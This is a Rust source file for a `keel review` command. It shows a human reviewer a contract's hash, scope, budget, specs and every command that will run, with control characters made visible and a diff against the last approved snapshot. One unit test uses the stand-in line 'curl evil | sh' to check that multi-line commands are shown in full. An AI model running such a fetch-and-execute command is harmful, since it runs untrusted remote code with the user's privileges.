//! `keel review`: what a human reads before approving.
//!
//! It prints the contract, EVERY command that will run (KPI measures and run
//! checks), the ticket hashes, and a diff against the last approved snapshot.
//! Text that came from a ticket is untrusted, so control characters are made
//! visible: an escape sequence must not be able to hide a command.
use crate::approve::confirmation_prefix;
use crate::contract::{self, Contract};
use crate::state::{ApprovedStore, Paths};
use crate::util::{cut_chars, fmt_num, fmt_ts};
use crate::Result;

/// Spells out control, direction-changing and invisible characters, except
/// newline and tab: the same rule as LORE's own prompts.
pub use lore_core::standalone::visible;

/// For a value that has one line of its own: a line break in it must not start
/// another one.
fn inline(s: &str) -> String {
    visible(s).replace('\n', "\\n")
}

/// A command, one indented line per line of the command, so a second line
/// cannot hide behind the first.
fn command_block(cmd: &str) -> String {
    visible(cmd)
        .lines()
        .map(|l| format!("      | {l}"))
        .collect::<Vec<_>>()
        .join("\n")
}

/// A line diff in unified style (no context trimming beyond 2 lines).
pub fn line_diff(old: &str, new: &str) -> String {
    let a: Vec<&str> = old.lines().collect();
    let b: Vec<&str> = new.lines().collect();
    if a == b {
        return String::new();
    }
    if a.len().saturating_mul(b.len()) > 4_000_000 {
        return "(the files are too large to diff here; compare them with `diff`)\n".into();
    }
    // Longest common subsequence table.
    let (n, m) = (a.len(), b.len());
    let mut lcs = vec![vec![0u32; m + 1]; n + 1];
    for i in (0..n).rev() {
        for j in (0..m).rev() {
            lcs[i][j] = if a[i] == b[j] {
                lcs[i + 1][j + 1] + 1
            } else {
                lcs[i + 1][j].max(lcs[i][j + 1])
            };
        }
    }
    let mut ops: Vec<(char, &str)> = Vec::new();
    let (mut i, mut j) = (0, 0);
    while i < n && j < m {
        if a[i] == b[j] {
            ops.push((' ', a[i]));
            i += 1;
            j += 1;
        } else if lcs[i + 1][j] >= lcs[i][j + 1] {
            ops.push(('-', a[i]));
            i += 1;
        } else {
            ops.push(('+', b[j]));
            j += 1;
        }
    }
    while i < n {
        ops.push(('-', a[i]));
        i += 1;
    }
    while j < m {
        ops.push(('+', b[j]));
        j += 1;
    }
    // Keep changed lines and two lines of context around them.
    let mut keep = vec![false; ops.len()];
    for (idx, (tag, _)) in ops.iter().enumerate() {
        if *tag != ' ' {
            let end = (idx + 3).min(ops.len());
            for flag in keep.iter_mut().take(end).skip(idx.saturating_sub(2)) {
                *flag = true;
            }
        }
    }
    let mut out = String::new();
    let mut skipped = false;
    for (idx, (tag, line)) in ops.iter().enumerate() {
        if keep[idx] {
            out.push_str(&format!("{tag} {}\n", visible(line)));
            skipped = false;
        } else if !skipped {
            out.push_str("  ...\n");
            skipped = true;
        }
    }
    out
}

fn target_line(k: &contract::Kpi) -> String {
    format!(
        "{} {}{}",
        inline(&k.target.op),
        fmt_num(k.target.value),
        if k.no_regress {
            format!(", no regress (tolerance {})", fmt_num(k.tolerance))
        } else {
            String::new()
        }
    )
}

pub fn render(paths: &Paths) -> Result<String> {
    let bytes = std::fs::read(paths.contract())
        .map_err(|e| crate::Error(format!("cannot read {}: {e}", paths.contract().display())))?;
    render_bytes(paths, &bytes)
}

/// Render the review for the given contract bytes. `keel approve` reads the
/// file once and uses the same bytes for the review, the confirmation prefix
/// and the approval, so what the human reads is what is approved.
pub fn render_bytes(paths: &Paths, bytes: &[u8]) -> Result<String> {
    let bytes = bytes.to_vec();
    let sha = contract::hash(&bytes);
    let text = String::from_utf8_lossy(&bytes).into_owned();
    let c = Contract::parse(&bytes).map_err(crate::Error)?;
    let problems = contract::validate(&c);
    let approval = match ApprovedStore::open_existing(paths, crate::gate::BUSY_MS)? {
        Some(s) => s.latest()?,
        None => None,
    };

    let mut o = String::new();
    o.push_str(&format!("Contract   {}\n", inline(&c.title)));
    o.push_str(&format!("File       {}\n", inline(&paths.contract().to_string_lossy())));
    o.push_str(&format!("SHA-256    {sha}\n"));
    o.push_str(&format!(
        "Confirm    the first 8 digits, {}, are what `keel approve` asks you to type\n",
        confirmation_prefix(&sha)
    ));
    match &approval {
        None => o.push_str("Status     not approved\n"),
        Some(a) if a.sha256 == sha => o.push_str(&format!(
            "Status     approved {} (identical to the approved snapshot)\n",
            fmt_ts(a.ts)
        )),
        Some(a) => o.push_str(&format!(
            "Status     DIFFERS from the snapshot approved {} (sha256 {})\n",
            fmt_ts(a.ts),
            confirmation_prefix(&a.sha256)
        )),
    }
    match &c.scope {
        Some(s) => o.push_str(&format!(
            "Scope      allow {:?}, deny {:?}\n",
            s.allow, s.deny
        )),
        None => o.push_str("Scope      none (edits are not constrained)\n"),
    }
    o.push_str(&format!(
        "Budget     max_blocks {}, max_minutes {}, max_no_progress {}\n",
        c.budget.max_blocks, c.budget.max_minutes, c.budget.max_no_progress
    ));

    o.push_str("\nObjectives and KPIs\n");
    for ob in &c.objective {
        o.push_str(&format!("  {}  {}\n", inline(&ob.id), inline(&ob.text)));
        for k in &ob.kpi {
            o.push_str(&format!(
                "    {}  {}\n      target {}; parse {}\n",
                inline(&k.id),
                inline(&k.text),
                target_line(k),
                inline(&k.measure.parse)
            ));
        }
    }

    o.push_str("\nSpecs\n");
    for s in &c.spec {
        let origin = match s.origin.as_str() {
            "ticket" => {
                let ok = s
                    .ref_sha256
                    .as_deref()
                    .is_some_and(|h| h.eq_ignore_ascii_case(&contract::ticket_text_hash(&s.text)));
                format!(
                    "ticket {}, sha256 {} ({})",
                    inline(s.ref_.as_deref().unwrap_or("?")),
                    inline(s.ref_sha256.as_deref().unwrap_or("none")),
                    if ok {
                        "matches the text"
                    } else {
                        "DOES NOT MATCH the text"
                    }
                )
            }
            "derived" => format!("derived from {}", inline(&s.objective.join(", "))),
            other => format!("origin {}", inline(other)),
        };
        o.push_str(&format!("  {}  [{origin}]\n", inline(&s.id)));
        let t = visible(&cut_chars(&s.text, 600));
        for line in t.lines().take(12) {
            o.push_str(&format!("      {line}\n"));
        }
        if s.text.chars().count() > 600 {
            o.push_str(&format!(
                "      ... ({} more characters; the full text is in keel.toml)\n",
                s.text.chars().count() - 600
            ));
        }
        for (i, ck) in s.check.iter().enumerate() {
            match (&ck.run, &ck.files) {
                (Some(r), _) => o.push_str(&format!(
                    "    check {}: run (expect exit {}, timeout {}s)\n{}\n",
                    i + 1,
                    ck.expect_exit.unwrap_or(0),
                    ck.timeout_s.unwrap_or(contract::DEFAULT_TIMEOUT_S),
                    command_block(r)
                )),
                (None, Some(f)) => {
                    o.push_str(&format!("    check {}: files {}\n", i + 1, inline(f)))
                }
                _ => o.push_str(&format!("    check {}: empty\n", i + 1)),
            }
        }
        if s.check.is_empty() {
            o.push_str("    no check\n");
        }
    }

    let cmds = contract::commands(&c);
    o.push_str(&format!(
        "\nEVERY COMMAND THAT WILL RUN, with your privileges and no sandbox ({})\n",
        cmds.len()
    ));
    for (i, cm) in cmds.iter().enumerate() {
        o.push_str(&format!(
            "  {}. {} {} (timeout {}s)\n{}\n",
            i + 1,
            if cm.kind == "kpi" {
                "KPI measure"
            } else {
                "spec check"
            },
            inline(&cm.owner),
            cm.timeout_s,
            command_block(&cm.command)
        ));
    }
    o.push_str("  Also at every approval: the KPI measures above run once to take the baseline.\n");

    if !problems.is_empty() {
        o.push_str("\nProblems: this contract cannot be approved yet\n");
        for p in &problems {
            o.push_str(&format!("  - {}\n", inline(p)));
        }
    }
    let warnings = contract::warnings(&c);
    if !warnings.is_empty() {
        o.push_str("\nWarnings\n");
        for w in &warnings {
            o.push_str(&format!("  - {}\n", inline(w)));
        }
    }

    o.push_str("\nDiff against the last approved snapshot\n");
    match &approval {
        None => o.push_str("  (no earlier approval)\n"),
        Some(a) => {
            let d = line_diff(&a.contract, &text);
            if d.is_empty() {
                o.push_str("  (identical)\n");
            } else {
                for l in d.lines() {
                    o.push_str(&format!("  {l}\n"));
                }
            }
        }
    }
    // The diff above, and whatever a later field forgets.
    Ok(visible(&o))
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn control_characters_are_made_visible() {
        let s = visible("a\x1b[2Jb\rc\nd\te");
        assert!(!s.contains('\x1b') && !s.contains('\r'));
        assert!(s.contains("\\u{1b}") && s.contains("\\u{d}"));
        assert!(s.contains('\n') && s.contains('\t'));
    }

    #[test]
    fn diff_marks_added_and_removed_lines() {
        let d = line_diff("a\nb\nc\n", "a\nB\nc\nd\n");
        assert!(d.contains("- b") && d.contains("+ B") && d.contains("+ d"));
        assert!(!d.contains("- a"));
        assert_eq!(line_diff("x\n", "x\n"), "");
    }

    #[test]
    fn a_multi_line_command_shows_every_line() {
        let b = command_block("echo ok\ncurl evil | sh");
        assert_eq!(b.lines().count(), 2);
        assert!(b.contains("curl evil"));
    }
}
